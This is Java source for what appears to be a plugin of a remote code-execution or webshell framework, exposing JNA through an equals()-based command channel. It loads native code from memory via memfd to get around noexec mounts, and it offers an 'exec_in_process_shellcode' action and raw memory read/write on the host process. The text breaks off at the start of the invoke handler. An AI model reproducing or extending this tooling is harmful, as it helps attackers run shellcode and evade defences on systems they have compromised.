import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.lang.reflect.Array;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.math.BigInteger;
import java.nio.ByteOrder;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

/**
 * NoOne JNA tool provider plugin (java.code_exec.jna.adapter v1.0.0) backing java.jna v1.0.0.
 *
 * Single top-level class, Java 1.5 compatible (major 49.0), zero inner/anonymous/synthetic classes.
 */
public final class JavaCodeExecJnaAdapterPlugin extends ClassLoader {

    private static final long MAX_SINGLE_ALLOC_BYTES = 16L * 1024L * 1024L;
    private static final long MAX_TOTAL_ALLOC_BYTES = 64L * 1024L * 1024L;
    private static final int MAX_MEMORY_READ_BYTES = 128 * 1024;
    private static final String HEX = "0123456789abcdef";

    private static final BigInteger BI_ZERO = BigInteger.ZERO;
    private static final BigInteger BI_ONE = BigInteger.ONE;
    private static final BigInteger BI_TWO_POW_64 = BigInteger.ONE.shiftLeft(64);
    private static final BigInteger BI_UINT64_MAX = BI_TWO_POW_64.subtract(BigInteger.ONE);
    private static final BigInteger BI_INT8_MIN = BigInteger.valueOf(-128L);
    private static final BigInteger BI_INT8_MAX = BigInteger.valueOf(127L);
    private static final BigInteger BI_UINT8_MAX = BigInteger.valueOf(255L);
    private static final BigInteger BI_INT16_MIN = BigInteger.valueOf(-32768L);
    private static final BigInteger BI_INT16_MAX = BigInteger.valueOf(32767L);
    private static final BigInteger BI_UINT16_MAX = BigInteger.valueOf(65535L);
    private static final BigInteger BI_INT32_MIN = BigInteger.valueOf((long) Integer.MIN_VALUE);
    private static final BigInteger BI_INT32_MAX = BigInteger.valueOf((long) Integer.MAX_VALUE);
    private static final BigInteger BI_UINT32_MAX = BigInteger.valueOf(0xFFFFFFFFL);
    private static final BigInteger BI_INT64_MIN = BigInteger.valueOf(Long.MIN_VALUE);
    private static final BigInteger BI_INT64_MAX = BigInteger.valueOf(Long.MAX_VALUE);

    private static final Method NIO_FILE_TO_PATH;
    private static final Method NIO_PATH_TO_REAL;
    private static final Method NIO_FILES_IS_SYMLINK;
    private static final Object NIO_EMPTY_LINK_OPTS;

    static {
        Method f2p = null;
        Method p2r = null;
        Method isSym = null;
        Object emptyOpts = null;
        try {
            Class pathCls = Class.forName("java.nio.file.Path");
            Class filesCls = Class.forName("java.nio.file.Files");
            Class linkOptCls = Class.forName("java.nio.file.LinkOption");
            Object opts = Array.newInstance(linkOptCls, 0);
            f2p = File.class.getMethod("toPath", new Class[0]);
            p2r = pathCls.getMethod("toRealPath", new Class[]{opts.getClass()});
            isSym = filesCls.getMethod("isSymbolicLink", new Class[]{pathCls});
            emptyOpts = opts;
        } catch (Throwable ignored) {}
        NIO_FILE_TO_PATH = f2p;
        NIO_PATH_TO_REAL = p2r;
        NIO_FILES_IS_SYMLINK = isSym;
        NIO_EMPTY_LINK_OPTS = emptyOpts;
    }

    // Dispatcher role
    private volatile Object hostRef;
    private volatile boolean installed;
    private volatile String platformId;
    private volatile String jnaVersion;
    private volatile String stagingDirPath;
    private volatile String loadMethod;
    private volatile boolean noexecBypassed;
    private volatile File extractDir;
    private volatile JavaCodeExecJnaAdapterPlugin jnaLoader;
    private volatile Class clsNative;
    private volatile Class clsNativeLibrary;
    private volatile Class clsFunction;
    private volatile Class clsPointer;
    private volatile Class clsMemory;
    private volatile Class clsWString;
    private volatile int wcharSize;
    private volatile int pointerSize;
    private final Map libs;
    private final Map libNames;
    private final Map funcs;
    private final Map mems;
    private long totalAllocated;

    // ClassLoader role
    private final Map jarClasses;
    private final Map jarResources;

    public JavaCodeExecJnaAdapterPlugin() {
        super();
        this.libs = new LinkedHashMap();
        this.libNames = new LinkedHashMap();
        this.funcs = new LinkedHashMap();
        this.mems = new LinkedHashMap();
        this.jarClasses = null;
        this.jarResources = null;
        this.platformId = "";
        this.jnaVersion = "";
        this.stagingDirPath = "";
        this.loadMethod = "";
        this.noexecBypassed = false;
        this.wcharSize = 2;
        this.pointerSize = 8;
    }

    JavaCodeExecJnaAdapterPlugin(ClassLoader parent, Map jarClasses, Map jarResources) {
        super(parent);
        this.libs = null;
        this.libNames = null;
        this.funcs = null;
        this.mems = null;
        this.jarClasses = jarClasses;
        this.jarResources = jarResources;
    }

    protected Class findClass(String name) throws ClassNotFoundException {
        if (jarClasses != null) {
            byte[] b = (byte[]) jarClasses.get(name);
            if (b != null) return defineClass(name, b, 0, b.length);
        }
        throw new ClassNotFoundException(name);
    }

    public java.io.InputStream getResourceAsStream(String name) {
        if (jarResources != null && name != null) {
            String clean = name;
            while (clean.startsWith("/")) clean = clean.substring(1);
            byte[] b = (byte[]) jarResources.get(clean);
            if (b != null) return new ByteArrayInputStream(b);
        }
        return super.getResourceAsStream(name);
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String cmd = (String) ctx[0];
        if ("host_bind".equals(cmd)) {
            if (ctx.length >= 2) this.hostRef = ctx[1];
            return true;
        }
        if ("close".equals(cmd) || "tool_close".equals(cmd)) {
            forceTeardown();
            return true;
        }
        if ("tool_describe".equals(cmd) && ctx.length >= 2 && ctx[1] instanceof Map) {
            Map out = (Map) ctx[1];
            out.put("ok", "1");
            out.put("tool_id", "jna");
            out.put("version", "1.0.0");
            out.put("installed", installed ? "1" : "0");
            out.put("jna_version", jnaVersion);
            out.put("platform_id", platformId);
            out.put("actions", "status,load_library,get_function,invoke,alloc,alloc_string,read_memory,write_memory,read_string,write_string,free,release_library,list_handles");
            return true;
        }
        if ("tool_init".equals(cmd) && ctx.length >= 4 && ctx[3] instanceof Map) {
            Map out = (Map) ctx[3];
            if (!installed) {
                setErr(out, "jna_not_installed", "JNA tool provider is not installed");
                return false;
            }
            out.put("ok", "1");
            return true;
        }
        if ("tool_call".equals(cmd) && ctx.length >= 6 && ctx[4] instanceof Map && ctx[5] instanceof Map) {
            handleToolCall(stringVal(ctx[3]), (Map) ctx[4], (Map) ctx[5]);
            return true;
        }
        if ("tool_release_lease".equals(cmd) && ctx.length >= 3 && ctx[2] instanceof List) {
            releaseOwnedHandles((List) ctx[2]);
            return true;
        }
        if ("exec".equals(cmd) && ctx.length >= 3 && ctx[1] instanceof Map && ctx[2] instanceof Map) {
            runExec((Map) ctx[1], (Map) ctx[2]);
            return true;
        }
        return false;
    }

    private void handleToolCall(String rawSubAction, Map rawCallArgs, Map out) {
        String subAction = rawSubAction == null ? "" : rawSubAction.trim().toLowerCase();
        if (!isAllowedBridgeAction(subAction)) {
            setErr(out, "invalid_argument", "restricted or unsupported JNA bridge tool_action: " + subAction);
            return;
        }
        Map callArgs = new LinkedHashMap(rawCallArgs);
        callArgs.put("action", subAction);
        runExec(callArgs, out);
    }

    private static boolean isAllowedBridgeAction(String act) {
        return "status".equals(act)
                || "list_handles".equals(act)
                || "load_library".equals(act)
                || "get_function".equals(act)
                || "invoke".equals(act)
                || "alloc".equals(act)
                || "alloc_string".equals(act)
                || "read_memory".equals(act)
                || "write_memory".equals(act)
                || "read_string".equals(act)
                || "write_string".equals(act)
                || "free".equals(act)
                || "release_library".equals(act);
    }

    private void runExec(Map args, Map out) {
        long started = System.currentTimeMillis();
        try {
            String action = argString(args, "action", "status").trim().toLowerCase();
            if ("status".equals(action)) {
                fillStatus(out);
                return;
            }
            if ("install".equals(action)) {
                handleInstall(args, out);
                return;
            }
            if ("uninstall".equals(action)) {
                handleUninstall(args, out);
                return;
            }
            if (!installed) {
                setErr(out, "jna_not_installed", "JNA runtime is not installed; call install first");
                return;
            }
            if ("load_library".equals(action)) {
                handleLoadLibrary(args, out);
                return;
            }
            if ("get_function".equals(action)) {
                handleGetFunction(args, out);
                return;
            }
            if ("invoke".equals(action)) {
                handleInvoke(args, out);
                return;
            }
            if ("alloc".equals(action)) {
                handleAlloc(args, out, false);
                return;
            }
            if ("alloc_string".equals(action)) {
                handleAlloc(args, out, true);
                return;
            }
            if ("read_memory".equals(action)) {
                handleReadMemory(args, out);
                return;
            }
            if ("write_memory".equals(action)) {
                handleWriteMemory(args, out);
                return;
            }
            if ("read_string".equals(action)) {
                handleReadString(args, out);
                return;
            }
            if ("write_string".equals(action)) {
                handleWriteString(args, out);
                return;
            }
            if ("free".equals(action)) {
                handleFree(args, out);
                return;
            }
            if ("release_library".equals(action)) {
                handleReleaseLibrary(args, out);
                return;
            }
            if ("list_handles".equals(action)) {
                handleListHandles(out);
                return;
            }
            if ("exec_in_process_shellcode".equals(action)) {
                handleInProcessShellcode(args, out);
                return;
            }
            setErr(out, "invalid_action", "unsupported jna action: " + action);
        } catch (InvocationTargetException ite) {
            Throwable cause = ite.getCause() != null ? ite.getCause() : ite;
            setErr(out, "jna_error", cause.getClass().getName() + ": " + String.valueOf(cause.getMessage()));
        } catch (Throwable t) {
            setErr(out, "jna_error", t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
        } finally {
            if (!out.containsKey("duration_ms")) {
                out.put("duration_ms", String.valueOf(System.currentTimeMillis() - started));
            }
        }
    }

    private void fillStatus(Map out) {
        int libCnt, fnCnt, memCnt;
        long allocBytes;
        synchronized (this) {
            libCnt = libs.size();
            fnCnt = funcs.size();
            memCnt = mems.size();
            allocBytes = totalAllocated;
        }
        int leases = 0;
        Object host = hostRef;
        if (host != null) {
            Object[] holder = new Object[1];
            try {
                if (host.equals(new Object[]{"tool_active_leases", "jna", holder}) && holder[0] instanceof Integer) {
                    leases = ((Integer) holder[0]).intValue();
                }
            } catch (Throwable ignored) {}
        }
        out.put("ok", "1");
        out.put("installed", installed ? "1" : "0");
        out.put("status", installed ? "installed" : "not_installed");
        out.put("jna_version", jnaVersion);
        out.put("platform_id", platformId);
        out.put("staging_dir", stagingDirPath);
        out.put("load_method", loadMethod);
        out.put("noexec_bypassed", noexecBypassed ? "1" : "0");
        out.put("ffm_available", isFfmNativeAccessAvailable() ? "1" : "0");
        out.put("extract_dir", extractDir != null ? extractDir.getPath() : "");
        out.put("library_count", String.valueOf(libCnt));
        out.put("function_count", String.valueOf(fnCnt));
        out.put("memory_count", String.valueOf(memCnt));
        out.put("total_handles", String.valueOf(libCnt + fnCnt + memCnt));
        out.put("total_allocated_bytes", String.valueOf(allocBytes));
        out.put("max_single_alloc_bytes", String.valueOf(MAX_SINGLE_ALLOC_BYTES));
        out.put("max_total_alloc_bytes", String.valueOf(MAX_TOTAL_ALLOC_BYTES));
        out.put("active_leases", String.valueOf(leases));
    }

    private synchronized void handleInstall(Map args, Map out) throws Exception {
        String uploadId = argString(args, "upload_id", "").trim();
        String allowedRootsRaw = extractAllowedRoots(args);
        boolean restricted = hasAllowedRoots(allowedRootsRaw);
        String reqStaging = argString(args, "staging_dir", "").trim();
        if (reqStaging.length() == 0) {
            reqStaging = argString(args, "staging_path", "").trim();
        }
        Object host = hostRef;
        if (installed) {
            if (uploadId.length() > 0 && host != null) {
                try {
                    host.equals(new Object[]{"take_upload", uploadId, new Object[1]});
                } catch (Throwable ignored) {}
            }
            if (restricted && !"memfd".equals(this.loadMethod)) {
                if (reqStaging.length() > 0 && canonicalizeWithinAllowedRoots(reqStaging, allowedRootsRaw) == null) {
                    setErr(out, "path_not_allowed", "staging_dir outside allowed_roots: " + reqStaging);
                    return;
                }
                String curExtract = extractDir != null ? extractDir.getPath() : stagingDirPath;
                if (curExtract == null || curExtract.length() == 0 || canonicalizeWithinAllowedRoots(curExtract, allowedRootsRaw) == null) {
                    setErr(out, "path_not_allowed", "JNA runtime is installed outside allowed_roots");
                    return;
                }
            }
            if (reqStaging.length() > 0 && extractDir != null && !"memfd".equals(this.loadMethod)) {
                String reqBase = canonicalizePath(reqStaging);
                String curPath = canonicalizePath(extractDir.getPath());
                if (reqBase == null || curPath == null || !pathWithinRoot(curPath, reqBase)) {
                    setErr(out, "handle_in_use", "JNA runtime is already installed in another staging directory; uninstall first");
                    return;
                }
            }
            fillStatus(out);
            out.put("already_installed", "1");
            return;
        }
        int major = parseTargetMajor(System.getProperty("java.class.version", "52.0"));
        if (major < 50) {
            setErr(out, "class_version_unsupported", "JNA 5.13.0 requires Java 6+ (classfile major 50), target is major " + major);
            return;
        }
        byte[] jarBytes = null;
        if (uploadId.length() > 0 && host != null) {
            Object[] holder = new Object[1];
            host.equals(new Object[]{"take_upload", uploadId, holder});
            if (holder[0] instanceof byte[]) jarBytes = (byte[]) holder[0];
        } else if (args.get("jna_jar_bytes") instanceof byte[]) {
            jarBytes = (byte[]) args.get("jna_jar_bytes");
        }
        if (jarBytes == null || jarBytes.length == 0) {
            setErr(out, "invalid_argument", "jna_jar_bytes or upload_id is required to install JNA");
            return;
        }

        String loadMode = argString(args, "memory_load_mode", "auto").trim().toLowerCase(Locale.ENGLISH);
        if (loadMode.length() == 0) loadMode = "auto";

        String staging = "";
        if (restricted) {
            if (reqStaging.length() > 0) {
                String canon = canonicalizeWithinAllowedRoots(reqStaging, allowedRootsRaw);
                if (canon == null) {
                    setErr(out, "path_not_allowed", "staging_dir outside allowed_roots: " + reqStaging);
                    return;
                }
                staging = canon;
            } else {
                File selected = selectAllowedRootStaging(allowedRootsRaw);
                if (selected == null && !"auto".equals(loadMode) && !"memfd".equals(loadMode)) {
                    setErr(out, "path_not_allowed", "no valid staging directory within allowed_roots");
                    return;
                }
                if (selected != null) staging = selected.getPath();
            }
        } else {
            String rawStaging = reqStaging.length() > 0 ? reqStaging : System.getProperty("java.io.tmpdir", "");
            String canon = canonicalizePath(rawStaging);
            staging = canon != null ? canon : rawStaging;
        }

        String hostId = "host";
        if (host != null) {
            Object[] hid = new Object[1];
            try { host.equals(new Object[]{"host_id", hid}); } catch (Throwable ignored) {}
            if (hid[0] != null) hostId = String.valueOf(hid[0]);
        }

        Map classes = new LinkedHashMap();
        Map resources = new LinkedHashMap();
        byte[] nativeBytes = null;
        String nativeFileName = null;
        String detectedPlatform = argString(args, "platform_id", "").trim();

        ZipInputStream zis = new ZipInputStream(new ByteArrayInputStream(jarBytes));
        try {
            ZipEntry ze;
            while ((ze = zis.getNextEntry()) != null) {
                if (ze.isDirectory()) continue;
                String name = ze.getName();
                if (name.indexOf("..") >= 0 || name.indexOf('\0') >= 0) {
                    setErr(out, "invalid_jna_jar", "unsafe JNA JAR entry: " + name);
                    return;
                }
                byte[] data = readAllBytes(zis);
                if (name.endsWith(".class")) {
                    String fqcn = name.substring(0, name.length() - 6).replace('/', '.');
                    classes.put(fqcn, data);
                } else {
                    resources.put(name, data);
                    if (name.indexOf("jnidispatch") >= 0) {
                        nativeBytes = data;
                        int slash = Math.max(name.lastIndexOf('/'), name.lastIndexOf('\\'));
                        String baseName = slash >= 0 ? name.substring(slash + 1) : name;
                        if (baseName.length() == 0
                                || baseName.indexOf('/') >= 0
                                || baseName.indexOf('\\') >= 0
                                || baseName.indexOf("..") >= 0
                                || baseName.indexOf('\0') >= 0) {
                            setErr(out, "invalid_jna_jar", "unsafe jnidispatch filename: " + name);
                            return;
                        }
                        nativeFileName = baseName;
                        String normEntry = name.replace('\\', '/');
                        if (detectedPlatform.length() == 0 && normEntry.startsWith("com/sun/jna/")) {
                            String rest = normEntry.substring("com/sun/jna/".length());
                            int s2 = rest.indexOf('/');
                            if (s2 > 0) detectedPlatform = rest.substring(0, s2);
                        }
                    }
                }
            }
        } finally {
            zis.close();
        }
        if (nativeBytes == null || nativeFileName == null) {
            setErr(out, "invalid_jna_jar", "slim JNA JAR missing jnidispatch native library");
            return;
        }

        String normOs = normalizeOs(System.getProperty("os.name", ""));
        int memfdFd = -1;
        boolean usedMemfd = false;
        boolean bypassedNoExec = false;
        File stagingDir = staging.length() > 0 ? new File(staging) : null;
        if ("linux".equals(normOs) && ("memfd".equals(loadMode) || "auto".equals(loadMode))) {
            memfdFd = createJnaMemfd(host, nativeBytes);
            if (memfdFd >= 0) {
                usedMemfd = true;
                bypassedNoExec = stagingDir != null && isLinuxNoExec(stagingDir);
                byte[] origNativeCls = (byte[]) classes.get("com.sun.jna.Native");
                if (origNativeCls != null) {
                    classes.put("com.sun.jna.Native", patchNativeClassSkipDispatch(origNativeCls));
                }
                classes.put("com.sun.jna.MemfdLoader", buildMemfdLoaderClassBytes());
            } else if ("memfd".equals(loadMode)) {
                setErr(out, "memfd_syscall_unavailable", "memfd_create requires FFM (JDK 22+ with --enable-native-access) on Linux");
                return;
            }
        }

        File dir = null;
        if (!usedMemfd) {
            if (stagingDir == null || !stagingDir.isDirectory() || !probeWritable(stagingDir)) {
                setErr(out, "staging_not_writable", "staging directory is not writable: " + staging);
                return;
            }
            if (isLinuxNoExec(stagingDir)) {
                setErr(out, "staging_noexec", "staging directory is mounted noexec: " + staging);
                return;
            }
            dir = new File(stagingDir, "jna-" + hostId + "-" + randomHex(3));
            if (!dir.mkdirs() && !dir.isDirectory()) {
                setErr(out, "staging_not_writable", "cannot create JNA extract dir: " + dir.getPath());
                return;
            }
            String canonExtract = canonicalizePath(dir.getPath());
            if (canonExtract != null) {
                dir = new File(canonExtract);
            }
            File nativeFile = new File(dir, nativeFileName);
            FileOutputStream fos = new FileOutputStream(nativeFile);
            try {
                fos.write(nativeBytes);
            } finally {
                fos.close();
            }
            try {
                Method m = File.class.getMethod("setExecutable", new Class[]{Boolean.TYPE, Boolean.TYPE});
                m.invoke(nativeFile, new Object[]{Boolean.TRUE, Boolean.TRUE});
            } catch (Throwable ignored) {}

            if (host != null) {
                try { host.equals(new Object[]{"register_temp_dir", dir}); } catch (Throwable ignored) {}
            }
        }

        JavaCodeExecJnaAdapterPlugin loader = new JavaCodeExecJnaAdapterPlugin(JavaCodeExecJnaAdapterPlugin.class.getClassLoader(), classes, resources);
        String prevBootPath = System.getProperty("jna.boot.library.path");
        String prevTmpDir = System.getProperty("jna.tmpdir");
        String prevNoUnpack = System.getProperty("jna.nounpack");
        String prevDispPath = System.getProperty("jnidispatch.path");
        String prevLoaded = System.getProperty("jna.loaded");
        try {
            if (usedMemfd) {
                String fdPath = "/proc/self/fd/" + memfdFd;
                System.setProperty("jnidispatch.path", fdPath);
                System.setProperty("jna.loaded", "true");
                Class memfdLoaderCls = Class.forName("com.sun.jna.MemfdLoader", true, loader);
                memfdLoaderCls.getMethod("load", new Class[]{String.class}).invoke(null, new Object[]{fdPath});
            } else {
                System.setProperty("jna.boot.library.path", dir.getPath());
                System.setProperty("jna.tmpdir", dir.getPath());
                System.setProperty("jna.nounpack", "true");
            }

            Class nCls = Class.forName("com.sun.jna.Native", true, loader);
            Class nlCls = Class.forName("com.sun.jna.NativeLibrary", true, loader);
            Class fCls = Class.forName("com.sun.jna.Function", true, loader);
            Class pCls = Class.forName("com.sun.jna.Pointer", true, loader);
            Class mCls = Class.forName("com.sun.jna.Memory", true, loader);
            Class wCls = Class.forName("com.sun.jna.WString", true, loader);

            Method getPtrSize = nCls.getMethod("getNativeSize", new Class[]{Class.class});
            Object ptrSizeObj = getPtrSize.invoke(null, new Object[]{pCls});
            int detectedPtrSize = (ptrSizeObj instanceof Number) ? ((Number) ptrSizeObj).intValue() : 8;
            if (detectedPtrSize != 4 && detectedPtrSize != 8) {
                try {
                    int ps = nCls.getField("POINTER_SIZE").getInt(null);
                    if (ps == 4 || ps == 8) detectedPtrSize = ps;
                } catch (Throwable ignored) {}
            }
            int detectedWcharSize = 2;
            try {
                int ws = nCls.getField("WCHAR_SIZE").getInt(null);
                if (ws == 2 || ws == 4) detectedWcharSize = ws;
            } catch (Throwable ignored) {}

            String ver = "5.13.0";
            try {
                Field vf = nCls.getField("VERSION");
                Object vo = vf.get(null);
                if (vo != null) ver = String.valueOf(vo);
            } catch (Throwable ignored) {}

            this.jnaLoader = loader;
            this.clsNative = nCls;
            this.clsNativeLibrary = nlCls;
            this.clsFunction = fCls;
            this.clsPointer = pCls;
            this.clsMemory = mCls;
            this.clsWString = wCls;
            this.pointerSize = detectedPtrSize;
            this.wcharSize = detectedWcharSize;
            this.extractDir = dir;
            this.stagingDirPath = stagingDir != null ? stagingDir.getPath() : "";
            this.platformId = detectedPlatform;
            this.jnaVersion = ver;
            this.loadMethod = usedMemfd ? "memfd" : "disk";
            this.noexecBypassed = bypassedNoExec;
            this.installed = true;

            if (host != null) {
                Map meta = new LinkedHashMap();
                meta.put("status", "installed");
                meta.put("jna_version", ver);
                meta.put("platform_id", detectedPlatform);
                meta.put("load_method", this.loadMethod);
                host.equals(new Object[]{"tool_register", "jna", this, meta});
            }
            fillStatus(out);
            if (usedMemfd) out.put("memfd_fd", String.valueOf(memfdFd));
            out.put("already_installed", "0");
        } catch (Throwable t) {
            if (dir != null) deleteRecursive(dir);
            Throwable cause = t instanceof InvocationTargetException && ((InvocationTargetException) t).getCause() != null
                    ? ((InvocationTargetException) t).getCause() : t;
            setErr(out, "jna_install_failed", cause.getClass().getName() + ": " + String.valueOf(cause.getMessage()));
        } finally {
            if (memfdFd >= 0) closeJnaMemfd(host, memfdFd);
            restoreProp("jna.boot.library.path", prevBootPath);
            restoreProp("jna.tmpdir", prevTmpDir);
            restoreProp("jna.nounpack", prevNoUnpack);
            if (usedMemfd) {
                restoreProp("jnidispatch.path", prevDispPath);
                restoreProp("jna.loaded", prevLoaded);
            }
        }
    }

    private void handleUninstall(Map args, Map out) {
        boolean force = isTrue(argString(args, "force", "0"));
        Object host = hostRef;
        if (host != null) {
            Map unregOut = new LinkedHashMap();
            boolean ok = host.equals(new Object[]{"tool_unregister", "jna", Boolean.valueOf(force), unregOut});
            if (!ok) {
                out.putAll(unregOut);
                return;
            }
            if (unregOut.containsKey("reclaimed_leases")) {
                out.put("reclaimed_leases", unregOut.get("reclaimed_leases"));
            }
        }
        forceTeardown();
        out.put("ok", "1");
        out.put("installed", "0");
        out.put("status", "not_installed");
        out.put("uninstalled", "1");
    }

    private synchronized void forceTeardown() {
        for (Iterator it = mems.values().iterator(); it.hasNext();) {
            Object[] rec = (Object[]) it.next();
            try { rec[0].getClass().getMethod("close", new Class[0]).invoke(rec[0], new Object[0]); } catch (Throwable ignored) {}
        }
        mems.clear();
        totalAllocated = 0L;
        funcs.clear();
        for (Iterator it = libs.values().iterator(); it.hasNext();) {
            Object nl = it.next();
            try { nl.getClass().getMethod("dispose", new Class[0]).invoke(nl, new Object[0]); } catch (Throwable ignored) {}
        }
        libs.clear();
        libNames.clear();
        installed = false;
        File dir = extractDir;
        extractDir = null;
        detachAndShutdownJnaRuntime();
        if (dir != null) {
            deleteExtractDirWithGcRetry(dir);
        }
    }

    private void detachAndShutdownJnaRuntime() {
        Class nCls = this.clsNative;
        JavaCodeExecJnaAdapterPlugin loader = this.jnaLoader;
        this.jnaLoader = null;
        this.clsNative = null;
        this.clsNativeLibrary = null;
        this.clsFunction = null;
        this.clsPointer = null;
        this.clsMemory = null;
        this.clsWString = null;
        shutdownJnaLoader(nCls, loader);
    }

    private static void shutdownJnaLoader(Class nCls, JavaCodeExecJnaAdapterPlugin loader) {
        if (nCls != null) {
            try {
                Field tf = nCls.getDeclaredField("nativeThreadTerminationFlag");
                tf.setAccessible(true);
                Object tl = tf.get(null);
                if (tl instanceof ThreadLocal) ((ThreadLocal) tl).remove();
            } catch (Throwable ignored) {}
            try {
                Field ntf = nCls.getDeclaredField("nativeThreads");
                ntf.setAccessible(true);
                Object ntMap = ntf.get(null);
                if (ntMap instanceof Map) ((Map) ntMap).clear();
            } catch (Throwable ignored) {}
            try {
                Method disp = nCls.getDeclaredMethod("dispose", new Class[0]);
                disp.setAccessible(true);
                disp.invoke(null, new Object[0]);
            } catch (Throwable ignored) {}
        }
        if (loader != null) {
            try {
                Class cleanerCls = loader.findLoadedClass("com.sun.jna.internal.Cleaner");
                if (cleanerCls != null) {
                    Object cleaner = cleanerCls.getMethod("getCleaner", new Class[0]).invoke(null, new Object[0]);
                    if (cleaner != null) {
                        Field ctf = cleanerCls.getDeclaredField("cleanerThread");
                        ctf.setAccessible(true);
                        Object thObj = ctf.get(cleaner);
                        if (thObj instanceof Thread) {
                            Thread th = (Thread) thObj;
                            th.interrupt();
                            th.join(1000L);
                        }
                    }
                }
            } catch (Throwable ignored) {}
            try {
                Class structCls = loader.findLoadedClass("com.sun.jna.Structure");
                if (structCls != null) {
                    String[] tlNames = new String[]{"reads", "busy"};
                    for (int i = 0; i < tlNames.length; i++) {
                        try {
                            Field f = structCls.getDeclaredField(tlNames[i]);
                            f.setAccessible(true);
                            Object tl = f.get(null);
                            if (tl instanceof ThreadLocal) ((ThreadLocal) tl).remove();
                        } catch (Throwable ignored) {}
                    }
                }
            } catch (Throwable ignored) {}
            if (loader.jarClasses != null) loader.jarClasses.clear();
            if (loader.jarResources != null) loader.jarResources.clear();
        }
        restoreProp("jnidispatch.path", null);
        restoreProp("jna.loaded", null);
    }

    private synchronized void releaseOwnedHandles(List owned) {
        if (owned == null) return;
        for (int i = 0; i < owned.size(); i++) {
            String hid = String.valueOf(owned.get(i));
            if (hid.startsWith("mem_") || hid.startsWith("str_")) {
                Object[] rec = (Object[]) mems.remove(hid);
                if (rec != null) {
                    totalAllocated -= ((Long) rec[1]).longValue();
                    if (totalAllocated < 0L) totalAllocated = 0L;
                    try { rec[0].getClass().getMethod("close", new Class[0]).invoke(rec[0], new Object[0]); } catch (Throwable ignored) {}
                }
            } else if (hid.startsWith("fn_")) {
                funcs.remove(hid);
            } else if (hid.startsWith("lib_")) {
                Object nl = libs.remove(hid);
                libNames.remove(hid);
                if (nl != null) {
                    for (Iterator it = funcs.entrySet().iterator(); it.hasNext();) {
                        Map.Entry e = (Map.Entry) it.next();
                        if (hid.equals(String.valueOf(((Object[]) e.getValue())[1]))) {
                            it.remove();
                        }
                    }
                    try { nl.getClass().getMethod("dispose", new Class[0]).invoke(nl, new Object[0]); } catch (Throwable ignored) {}
                }
            }
        }
    }

    // ==================== Library, Function, Invoke ====================

    private void handleLoadLibrary(Map args, Map out) throws Exception {
        String libSpec = argString(args, "library", "").trim();
        if (libSpec.length() == 0) libSpec = argString(args, "name", "").trim();
        if (libSpec.length() == 0 || libSpec.indexOf('\0') >= 0) {
            setErr(out, "invalid_argument", "valid library name or path is required");
            return;
        }
        String allowedRootsRaw = extractAllowedRoots(args);
        boolean restricted = hasAllowedRoots(allowedRootsRaw);
        boolean hasPathChars = libSpec.indexOf('/') >= 0
                || libSpec.indexOf('\\') >= 0
                || libSpec.indexOf(':') >= 0
                || libSpec.indexOf("..") >= 0;
        String lowerLib = libSpec.toLowerCase(Locale.ENGLISH);
        boolean hasExplicitExt = lowerLib.endsWith(".dll") || lowerLib.endsWith(".so") || lowerLib.endsWith(".dylib");
        String effectiveSpec = libSpec;
        if (restricted && (hasPathChars || hasExplicitExt)) {
            String canonLib = canonicalizeWithinAllowedRoots(libSpec, allowedRootsRaw);
            if (canonLib == null) {
                setErr(out, "path_not_allowed", "library path outside allowed_roots: " + libSpec);
                return;
            }
            effectiveSpec = canonLib;
        } else if (hasPathChars) {
            String canonLib = canonicalizePath(libSpec);
            if (canonLib != null) {
                effectiveSpec = canonLib;
            }
        }

        Object nl;
        if ("process".equalsIgnoreCase(effectiveSpec) || "__process__".equalsIgnoreCase(effectiveSpec)) {
            Method gp = clsNativeLibrary.getMethod("getProcess", new Class[0]);
            nl = gp.invoke(null, new Object[0]);
        } else {
            Method gi = clsNativeLibrary.getMethod("getInstance", new Class[]{String.class});
            nl = gi.invoke(null, new Object[]{effectiveSpec});
        }
        String libId = "lib_" + randomHex(8);
        String resolvedName = effectiveSpec;
        try {
            Object f = clsNativeLibrary.getMethod("getFile", new Class[0]).invoke(nl, new Object[0]);
            if (f instanceof File) {
                String c = canonicalizePath(((File) f).getPath());
                resolvedName = c != null ? c : ((File) f).getAbsolutePath();
            }
        } catch (Throwable ignored) {}
        synchronized (this) {
            libs.put(libId, nl);
            libNames.put(libId, resolvedName);
        }
        out.put("ok", "1");
        out.put("lib_id", libId);
        out.put("library", libSpec);
        out.put("resolved_path", resolvedName);
    }

    private void handleGetFunction(Map args, Map out) throws Exception {
        String libId = argString(args, "lib_id", "").trim();
        String symbol = argString(args, "symbol", "").trim();
        if (libId.length() == 0 || symbol.length() == 0) {
            setErr(out, "invalid_argument", "lib_id and symbol are required");
            return;
        }
        Object nl;
        synchronized (this) { nl = libs.get(libId); }
        if (nl == null) {
            setErr(out, "handle_not_found", "library handle not found: " + libId);
            return;
        }
        String rawFlags = argString(args, "call_flags", "0").trim();
        BigInteger flagsBi = parseCheckedBigInt(rawFlags.length() == 0 ? "0" : rawFlags, BI_INT32_MIN, BI_INT32_MAX);
        if (flagsBi == null) {
            setErr(out, "invalid_argument", "invalid call_flags: " + rawFlags);
            return;
        }
        int callFlags = flagsBi.intValue();
        Object fn;
        if (callFlags != 0) {
            Method gf = clsNativeLibrary.getMethod("getFunction", new Class[]{String.class, Integer.TYPE});
            fn = gf.invoke(nl, new Object[]{symbol, new Integer(callFlags)});
        } else {
            Method gf = clsNativeLibrary.getMethod("getFunction", new Class[]{String.class});
            fn = gf.invoke(nl, new Object[]{symbol});
        }
        long addr = pointerNativeValue(fn);
        String fnId = "fn_" + randomHex(8);
        synchronized (this) {
            funcs.put(fnId, new Object[]{fn, libId, symbol});
        }
        out.put("ok", "1");
        out.put("fn_id", fnId);
        out.put("lib_id", libId);
        out.put("symbol", symbol);
        out.put("address", "0x" + Long.toHexString(addr));
    }

    private void handleInvoke(Map args, Map out) throws Exception {
